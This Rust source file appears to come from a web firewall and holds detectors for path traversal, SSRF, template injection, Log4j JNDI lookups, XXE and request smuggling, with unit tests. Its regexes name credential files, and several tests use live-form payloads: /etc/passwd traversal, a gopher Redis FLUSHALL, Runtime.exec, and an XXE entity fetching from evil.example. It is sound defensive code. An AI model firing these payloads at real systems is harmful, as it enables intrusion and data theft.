//! The other detectors: path traversal resolved as a path, server-side
//! request forgery by the address a URL points at, template and XML entity
//! injection, out-of-band callback domains, and the oddities of the request
//! itself (NUL bytes, overlong UTF-8, header injection, smuggling).

use super::{Finding, Part, CERTAIN, STRONG, WEAK};
use crate::expr::ReqInfo;
use regex::Regex;
use std::net::{IpAddr, Ipv4Addr};
use std::sync::LazyLock;

fn finding(rule: &'static str, points: u32, why: impl Into<String>) -> Finding {
    Finding { rule, points, why: why.into() }
}

// ---------------------------------------------------------- traversal ----

/// Percent escapes undone again and again, with the encodings a file system
/// or an old server reads as dots and slashes (`%c0%ae`, `%u002e`, `\`).
fn as_path(v: &str) -> String {
    let mut s = v.to_string();
    for _ in 0..3 {
        if !s.contains('%') {
            break;
        }
        let lower = s.to_ascii_lowercase();
        let lower = lower.replace("%c0%ae", ".").replace("%e0%80%ae", ".").replace("%c0%af", "/").replace("%e0%80%af", "/").replace("%c1%9c", "/").replace("%c0%5c", "/").replace("%u002e", ".").replace("%u2215", "/").replace("%u2216", "/");
        let next = percent_encoding::percent_decode_str(&lower).decode_utf8_lossy().into_owned();
        if next == s {
            break;
        }
        s = next;
    }
    s.replace('\\', "/").replace('\u{2215}', "/").replace('\u{ff0e}', ".")
}

static SENSITIVE_FILE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)(^|/)(etc/(passwd|shadow|group|hosts|issue|crontab|sudoers|hostname)|proc/self/|windows/(win\.ini|system32)|win\.ini|boot\.ini|\.ssh/|\.aws/credentials|wp-config\.php|web\.config|\.env\b|\.git/|\.htpasswd|id_(rsa|ed25519|ecdsa)|var/log/|usr/local/etc/|root/)").unwrap()
});

pub fn traversal(value: &str) -> Vec<Finding> {
    let mut out = Vec::new();
    if !(value.contains("..") || value.contains('%') || value.contains('\0')) {
        return out;
    }
    let p = as_path(value);
    if p.contains("....//") || p.contains("..././") || p.contains("...//") {
        out.push(finding("100003", STRONG, "a traversal written to get past a filter (....//)"));
    }
    if let Some(nul) = p.find('\0') {
        if p[nul + 1..].starts_with('.') || p[..nul].contains('/') || p[..nul].contains('.') {
            out.push(finding("100003", STRONG, "a NUL byte cuts a file name"));
        }
    }
    // resolve the path: how far above where it starts does it climb?
    let mut depth: i64 = 0;
    let mut escapes = 0;
    let mut after = 0;
    // as the filter that strips "../" once would leave it
    let p = p.replace("....//", "../").replace("..././", "../").replace(".../", "../");
    let segs: Vec<&str> = p.split('/').collect();
    for (i, seg) in segs.iter().enumerate() {
        let seg = seg.trim();
        match seg {
            ".." => {
                if depth == 0 {
                    escapes += 1;
                    after = i + 1;
                } else {
                    depth -= 1;
                }
            }
            "" | "." => {}
            _ => depth += 1,
        }
    }
    if escapes == 0 {
        return out;
    }
    let rest = segs[after.min(segs.len())..].join("/");
    let sensitive = SENSITIVE_FILE.is_match(&rest);
    let (points, why) = match (sensitive, escapes) {
        (true, _) => (CERTAIN, format!("climbs {escapes} folder(s) up to a sensitive file")),
        (false, 3..) => (STRONG, format!("climbs {escapes} folders up")),
        (false, 2) => (STRONG, "climbs 2 folders up".to_string()),
        (false, _) => (WEAK, "climbs a folder up".to_string()),
    };
    out.push(finding("100003", points, why));
    out
}

// --------------------------------------------------------------- ssrf ----

const METADATA: &[&str] = &["169.254.169.254", "169.254.170.2", "metadata.google.internal", "metadata.goog", "100.100.100.200", "fd00:ec2::254", "metadata.azure.internal", "instance-data", "instance-data.ec2.internal"];
const OAST: &[&str] = &["oastify.com", "burpcollaborator.net", "interact.sh", "interactsh.com", "oast.pro", "oast.live", "oast.site", "oast.online", "oast.fun", "oast.me", "dnslog.cn", "ceye.io", "requestrepo.com", "canarytokens.com", "pipedream.net", "webhook.site", "xss.ht", "bxss.me"];

/// An IPv4 address however it is written: 2130706433, 0x7f000001, 0177.0.0.1, 127.1.
fn ipv4_any(host: &str) -> Option<(Ipv4Addr, bool)> {
    if let Ok(ip) = host.parse::<Ipv4Addr>() {
        return Some((ip, false));
    }
    let parts: Vec<&str> = host.split('.').collect();
    if parts.is_empty() || parts.len() > 4 || parts.iter().any(|p| p.is_empty()) {
        return None;
    }
    let num = |p: &str| -> Option<u64> {
        if let Some(h) = p.strip_prefix("0x").or_else(|| p.strip_prefix("0X")) {
            u64::from_str_radix(h, 16).ok()
        } else if p.len() > 1 && p.starts_with('0') {
            u64::from_str_radix(&p[1..], 8).ok()
        } else {
            p.parse().ok()
        }
    };
    let nums: Vec<u64> = parts.iter().map(|p| num(p)).collect::<Option<_>>()?;
    let n = nums.len();
    let mut v: u64 = 0;
    for (i, x) in nums.iter().enumerate() {
        if i + 1 < n {
            if *x > 255 {
                return None;
            }
            v = (v << 8) | x;
        } else {
            let bits = 8 * (4 - i as u32);
            if *x >= 1u64 << bits {
                return None;
            }
            v = (v << bits) | x;
        }
    }
    Some((Ipv4Addr::from(v as u32), true))
}

fn internal(ip: IpAddr) -> bool {
    match ip {
        IpAddr::V4(a) => a.is_loopback() || a.is_private() || a.is_link_local() || a.is_unspecified() || a.octets()[0] == 0 || (a.octets()[0] == 100 && (a.octets()[1] & 0xc0) == 64),
        IpAddr::V6(a) => a.is_loopback() || a.is_unspecified() || (a.segments()[0] & 0xfe00) == 0xfc00 || (a.segments()[0] & 0xffc0) == 0xfe80 || a.to_ipv4_mapped().is_some_and(|m| internal(IpAddr::V4(m))),
    }
}

/// Request forgery and callback findings for one value; `url_arg` is a field
/// whose name says it holds a URL (`url`, `redirect_uri`, `webhook`, ...).
pub fn ssrf(value: &str, url_arg: bool) -> Vec<Finding> {
    let mut out = Vec::new();
    let lower = value.to_ascii_lowercase();
    let mut at = 0;
    let mut n = 0;
    while let Some(p) = lower[at..].find("//") {
        let start = at + p;
        at = start + 2;
        n += 1;
        if n > 64 {
            break;
        }
        let scheme: String = lower[..start].trim_end_matches(':').chars().rev().take_while(|c| c.is_ascii_alphanumeric() || matches!(c, '+' | '-' | '.')).collect::<Vec<_>>().into_iter().rev().collect();
        if !lower[..start].ends_with(':') && !(start == 0 || lower[..start].ends_with('=') || lower[..start].ends_with(' ')) {
            continue;
        }
        let rest = &lower[start + 2..];
        let authority = &rest[..rest.find(['/', '?', '#', ' ', '\n', '"', '\'', '<', '>', '\\']).unwrap_or(rest.len())];
        let host_port = authority.rsplit('@').next().unwrap_or(authority);
        let host = if let Some(h) = host_port.strip_prefix('[') { h.split(']').next().unwrap_or(h) } else { host_port.split(':').next().unwrap_or(host_port) };
        let host = host.trim_end_matches('.');
        if host.is_empty() {
            continue;
        }
        if matches!(scheme.as_str(), "gopher" | "dict" | "tftp" | "jar" | "netdoc" | "ldap" | "ldaps") && !lower[..start].contains("jndi") {
            out.push(finding("100008", STRONG, format!("a {scheme}:// URL (request forgery)")));
        }
        if METADATA.iter().any(|m| host == *m) {
            out.push(finding("100008", CERTAIN, "a URL to a cloud metadata service"));
            continue;
        }
        if OAST.iter().any(|d| host.strip_suffix(d).is_some_and(|rest| rest.is_empty() || rest.ends_with('.'))) {
            out.push(finding("100006", STRONG, "an out-of-band callback domain (a scanner's probe)"));
            continue;
        }
        let ip = match host.parse::<IpAddr>() {
            Ok(ip) => Some((ip, false)),
            Err(_) => ipv4_any(host).map(|(a, odd)| (IpAddr::V4(a), odd)),
        };
        match ip {
            Some((ip, true)) if internal(ip) => out.push(finding("100008", STRONG, "an internal address written to hide what it is")),
            Some((ip, false)) if internal(ip) && url_arg => out.push(finding("100008", WEAK, "a URL argument pointing at an internal address")),
            _ if url_arg && (host == "localhost" || host.ends_with(".localhost") || host.ends_with(".internal")) => out.push(finding("100008", WEAK, "a URL argument pointing at an internal address")),
            _ if url_arg && scheme == "file" => out.push(finding("100008", STRONG, "a file:// URL in a URL argument")),
            _ => {}
        }
    }
    if url_arg && lower.trim_start().starts_with("file:") {
        out.push(finding("100008", STRONG, "a file:// URL in a URL argument"));
    }
    out
}

// ---------------------------------------------- templates and entities ----

static SSTI: LazyLock<Vec<(Regex, u32, &'static str)>> = LazyLock::new(|| {
    let r = |p: &str| Regex::new(&format!("(?i){p}")).unwrap();
    vec![
        (r(r"__(class|mro|subclasses|globals|builtins|init|import)__"), CERTAIN, "reaches Python internals (__class__, __globals__)"),
        (r(r"\b(lipsum|cycler|joiner|namespace|url_for|get_flashed_messages)\s*\.\s*__"), CERTAIN, "reaches Python internals (__class__, __globals__)"),
        (r(r"T\s*\(\s*java\.lang\.(Runtime|ProcessBuilder|System)\s*\)"), CERTAIN, "a Spring expression that runs Java"),
        (r(r"freemarker\.template\.utility\.(Execute|ObjectConstructor)|\?new\s*\(\s*\)"), CERTAIN, "a FreeMarker object that runs commands"),
        (r(r"getRuntime\s*\(\s*\)\s*\.\s*exec\s*\(|\bnew\s+java\.lang\.ProcessBuilder\b"), CERTAIN, "Java that runs a command"),
        (r(r"#set\s*\(\s*\$\w+\s*=[^)]*\)[\s\S]{0,80}\$\w+\.(getClass|forName|exec)"), CERTAIN, "a Velocity template that reaches classes"),
        (r(r"\{\{[^}]{0,40}\|\s*attr\s*\(|\{\{[^}]{0,60}\[\s*['\x22]__"), CERTAIN, "a Jinja filter that reaches internals"),
        (r(r"\{\{\s*\d+\s*[*+/-]\s*['\x22]?\d+['\x22]?\s*\}\}|\$\{\s*\d+\s*[*+/-]\s*\d+\s*\}|<%=\s*\d+\s*[*+/-]\s*\d+\s*%>|#\{\s*\d+\s*[*+/-]\s*\d+\s*\}|\{\{=\s*\d+\s*\*\s*\d+\s*\}\}|\$\{\{\s*\d+\s*\*\s*\d+\s*\}\}"), STRONG, "template arithmetic (a probe)"),
        (r(r"\{\{\s*(config|self|request|settings|application)\s*(\.\s*\w+\s*)*\}\}|\{%\s*(import|include|from)\s+['\x22]?os\b|\{%\s*set\s+\w+\s*=\s*['\x22]?\w*\.(__|popen|system)"), STRONG, "a template expression that reaches the server"),
        (r(r"\$\{\s*(T\(|new\s|@)|#\{\s*T\("), STRONG, "an expression-language call"),
    ]
});

/// A Log4j lookup that spells `${jndi:` once its own lookups are undone:
/// `${${::-j}${::-n}di:…}`, `${${lower:J}ndi:…}`, `${${env:X:-j}ndi:…}`.
pub fn log4j(value: &str) -> Vec<Finding> {
    let lower = value.to_ascii_lowercase();
    if !lower.contains("${") || lower.contains("${jndi:") {
        return Vec::new();
    }
    let mut v = lower;
    for _ in 0..8 {
        let next = LOOKUP.replace_all(&v, "$x").into_owned();
        if next == v {
            break;
        }
        v = next;
    }
    if v.contains("${jndi:") {
        vec![finding("100007", CERTAIN, "a JNDI lookup spelled with nested lookups")]
    } else {
        Vec::new()
    }
}

static LOOKUP: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"\$\{(?:(?:lower|upper|date|env|sys|main|java|k8s|docker|ctx|spring|web|base64|log4j)?:[^${}:]*:-|::-|lower:|upper:)(?P<x>[^${}]{0,8})\}").unwrap());

pub fn templates(value: &str) -> Vec<Finding> {
    if !value.bytes().any(|b| matches!(b, b'{' | b'_' | b'<' | b'#' | b'$' | b'(')) {
        return Vec::new();
    }
    SSTI.iter().filter(|(re, _, _)| re.is_match(value)).map(|(_, p, why)| finding("100009", *p, *why)).collect()
}

static XXE: LazyLock<Vec<(Regex, u32, &'static str)>> = LazyLock::new(|| {
    let r = |p: &str| Regex::new(&format!("(?i){p}")).unwrap();
    vec![
        (r(r"<!ENTITY\s+%\s*\w+\s+(SYSTEM|PUBLIC)"), CERTAIN, "an XML parameter entity from outside"),
        (r(r#"<!ENTITY\s+\w+\s+SYSTEM\s+['"](file|php|expect|jar|netdoc|gopher|https?|ftp|data):"#), CERTAIN, "an XML entity that reads a file or a URL"),
        (r(r"<!DOCTYPE[^>\[]*\[[\s\S]{0,400}<!ENTITY[^>]+(SYSTEM|PUBLIC)"), CERTAIN, "an XML entity that reads a file or a URL"),
        (r(r"<!ENTITY[^>]+(SYSTEM|PUBLIC)"), STRONG, "an external XML entity"),
        (r(r"<xi:include\b[^>]*href\s*=|<!DOCTYPE[^>]+SYSTEM\s+['\x22](https?|file):"), STRONG, "an XML include of an outside document"),
        (r(r"(<!ENTITY\s+\w+\s+['\x22](&\w+;){4,}){2,}"), STRONG, "nested XML entities (a billion laughs)"),
    ]
});

pub fn xml(value: &str) -> Vec<Finding> {
    if !value.contains("<!") && !value.contains("<xi:") {
        return Vec::new();
    }
    XXE.iter().filter(|(re, _, _)| re.is_match(value)).map(|(_, p, why)| finding("100010", *p, *why)).collect()
}

// ---------------------------------------------------------- the request ----

static OVERLONG: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"(?i)%c0%[a-f0-9]{2}|%c1%[a-f0-9]{2}|%e0%80%[a-f0-9]{2}|%f0%80%80%[a-f0-9]{2}").unwrap());
static IIS_U: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"(?i)%u[0-9a-f]{4}").unwrap());
static BAD_ESCAPE: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"%([^0-9a-fA-F]|[0-9a-fA-F][^0-9a-fA-F]|[0-9a-fA-F]?$)").unwrap());
static CRLF_HEADER: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"(?i)(\r\n|\r|\n)\s*(set-cookie|location|content-type|content-length|x-[\w-]+|refresh|access-control-[\w-]+)\s*:").unwrap());

/// Oddities of the request as a whole, each with the part it was found in.
pub fn anomalies(info: &ReqInfo) -> Vec<(Part, String, Finding)> {
    let mut out = Vec::new();
    let mut add = |part, name: &str, points, why: &str| out.push((part, name.to_string(), finding("100011", points, why)));
    for (part, raw) in [(Part::Path, info.path.as_str()), (Part::Query, info.query.as_str())] {
        if raw.is_empty() {
            continue;
        }
        let lower = raw.to_ascii_lowercase();
        if lower.contains("%00") || raw.contains('\0') {
            add(part, "", if part == Part::Path { STRONG } else { WEAK }, "a NUL byte");
        }
        if OVERLONG.is_match(raw) {
            add(part, "", STRONG, "overlong UTF-8 (an old trick to hide . and /)");
        }
        if IIS_U.is_match(raw) {
            add(part, "", STRONG, "%u encoding (an old IIS trick)");
        }
        if BAD_ESCAPE.is_match(raw) {
            add(part, "", WEAK, "a broken percent escape");
        }
        let decoded = crate::expr::url_decode(raw);
        if CRLF_HEADER.is_match(&decoded) {
            add(part, "", STRONG, "a line break followed by a header (response splitting)");
        }
    }
    for (k, v) in &info.headers {
        if v.contains('\r') || v.contains('\n') {
            add(Part::Header, k, STRONG, "a line break inside a header");
        }
    }
    let te: Vec<&str> = info.headers.iter().filter(|(k, _)| k == "transfer-encoding").map(|(_, v)| v.as_str()).collect();
    let cl: Vec<&str> = info.headers.iter().filter(|(k, _)| k == "content-length").map(|(_, v)| v.trim()).collect();
    if !te.is_empty() && !cl.is_empty() {
        add(Part::Header, "transfer-encoding", STRONG, "both Content-Length and Transfer-Encoding (request smuggling)");
    }
    if te.len() > 1 || te.iter().any(|v| {
        let codings: Vec<String> = v.split(',').map(|c| c.trim().to_ascii_lowercase()).collect();
        codings.last().map(|c| c.as_str()) != Some("chunked") || codings.iter().any(|c| !matches!(c.as_str(), "chunked" | "gzip" | "deflate" | "compress" | "identity" | "br")) || v.trim() != *v
    }) {
        add(Part::Header, "transfer-encoding", STRONG, "an odd Transfer-Encoding (request smuggling)");
    }
    if (cl.len() > 1 && cl.windows(2).any(|w| w[0] != w[1])) || cl.iter().any(|v| !v.bytes().all(|b| b.is_ascii_digit())) {
        add(Part::Header, "content-length", STRONG, "conflicting or odd Content-Length (request smuggling)");
    }
    match info.method.as_str() {
        "TRACE" | "TRACK" | "DEBUG" => add(Part::Path, "", WEAK, "a TRACE or DEBUG request"),
        m if m.is_empty() || !m.bytes().all(|b| b.is_ascii_uppercase() || b == b'-' || b == b'_') => add(Part::Path, "", WEAK, "an odd method"),
        _ => {}
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn worst(f: Vec<Finding>) -> u32 {
        f.iter().map(|f| f.points).max().unwrap_or(0)
    }

    #[test]
    fn traversals() {
        assert_eq!(worst(traversal("../../../../etc/passwd")), CERTAIN);
        assert_eq!(worst(traversal("..%c0%af..%c0%afetc%c0%afpasswd")), CERTAIN);
        assert_eq!(worst(traversal("..%252f..%252f..%252fwindows%252fwin.ini")), CERTAIN);
        assert_eq!(worst(traversal("....//....//etc/hosts")), CERTAIN);
        assert_eq!(worst(traversal("..\\..\\..\\boot.ini")), CERTAIN);
        assert_eq!(worst(traversal("../../secret")), STRONG);
        assert_eq!(worst(traversal("img/../../x")), WEAK);
        assert_eq!(worst(traversal("report.pdf%00.png")), STRONG);
        for ok in ["src/lib/../main.rs", "a/b/../../c", "1..2", "wait...", "../"] {
            assert!(worst(traversal(ok)) < STRONG, "{ok}");
        }
    }

    #[test]
    fn forgeries() {
        assert_eq!(worst(ssrf("http://169.254.169.254/latest/meta-data/", false)), CERTAIN);
        assert_eq!(worst(ssrf("http://metadata.google.internal/computeMetadata/v1/", true)), CERTAIN);
        assert_eq!(worst(ssrf("http://2130706433/admin", false)), STRONG);
        assert_eq!(worst(ssrf("http://0x7f000001/", false)), STRONG);
        assert_eq!(worst(ssrf("http://0177.0.0.1/", false)), STRONG);
        assert_eq!(worst(ssrf("gopher://127.0.0.1:6379/_FLUSHALL", true)), STRONG);
        assert_eq!(worst(ssrf("http://127.0.0.1:8080/", true)), WEAK);
        assert_eq!(worst(ssrf("http://localhost:3000/callback", true)), WEAK);
        assert_eq!(worst(ssrf("http://x.abc123.oastify.com", false)), STRONG);
        assert_eq!(worst(ssrf("http://127.0.0.1:8080/", false)), 0);
        assert_eq!(worst(ssrf("https://example.com/a?b=http://c.example", true)), 0);
        assert_eq!(worst(ssrf("version 1.2.3.4 // comment", false)), 0);
    }

    #[test]
    fn nested_log4j_lookups() {
        for v in ["${${::-j}${::-n}${::-d}${::-i}:rmi://e/a}", "${${lower:J}ndi:ldap://e/a}", "${${env:NONE:-j}ndi:ldap://e/a}", "${${upper:j}${lower:N}di:dns://e}"] {
            assert_eq!(log4j(v).len(), 1, "{v}");
        }
        for v in ["${HOME}/bin", "${user.name}", "${a:-b}", "price ${5}"] {
            assert!(log4j(v).is_empty(), "{v}");
        }
    }

    #[test]
    fn templates_and_entities() {
        assert_eq!(worst(templates("{{''.__class__.__mro__[1].__subclasses__()}}")), CERTAIN);
        assert_eq!(worst(templates("${T(java.lang.Runtime).getRuntime().exec('id')}")), CERTAIN);
        assert_eq!(worst(templates("{{7*7}}")), STRONG);
        assert_eq!(worst(templates("${7*7}")), STRONG);
        assert_eq!(worst(templates("{{ user.name }}, ${price} and {{ 'x' }}")), 0);
        assert_eq!(worst(xml("<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r>&x;</r>")), CERTAIN);
        assert_eq!(worst(xml("<!DOCTYPE r [<!ENTITY % p SYSTEM \"http://evil.example/x.dtd\"> %p;]>")), CERTAIN);
        assert_eq!(worst(xml("<?xml version=\"1.0\"?><!DOCTYPE html><r>hi</r>")), 0);
    }

    #[test]
    fn odd_requests() {
        let req = |path: &str, query: &str, headers: Vec<(&str, &str)>| ReqInfo {
            method: "GET".into(),
            path: path.into(),
            query: query.into(),
            headers: headers.into_iter().map(|(k, v)| (k.to_string(), v.to_string())).collect(),
            ..Default::default()
        };
        let worst = |i: &ReqInfo| anomalies(i).iter().map(|(_, _, f)| f.points).max().unwrap_or(0);
        assert_eq!(worst(&req("/a%00.php", "", vec![])), STRONG);
        assert_eq!(worst(&req("/%c0%ae%c0%ae/", "", vec![])), STRONG);
        assert_eq!(worst(&req("/", "r=x%0d%0aSet-Cookie:%20a=b", vec![])), STRONG);
        assert_eq!(worst(&req("/", "", vec![("content-length", "4"), ("transfer-encoding", "chunked")])), STRONG);
        assert_eq!(worst(&req("/", "", vec![("transfer-encoding", "xchunked")])), STRONG);
        assert_eq!(worst(&req("/", "", vec![("transfer-encoding", "gzip, chunked")])), 0);
        assert_eq!(worst(&req("/a%20b/c%2Fd", "q=50%25+off&x=%E4%BD%A0", vec![("content-length", "10")])), 0);
    }
}
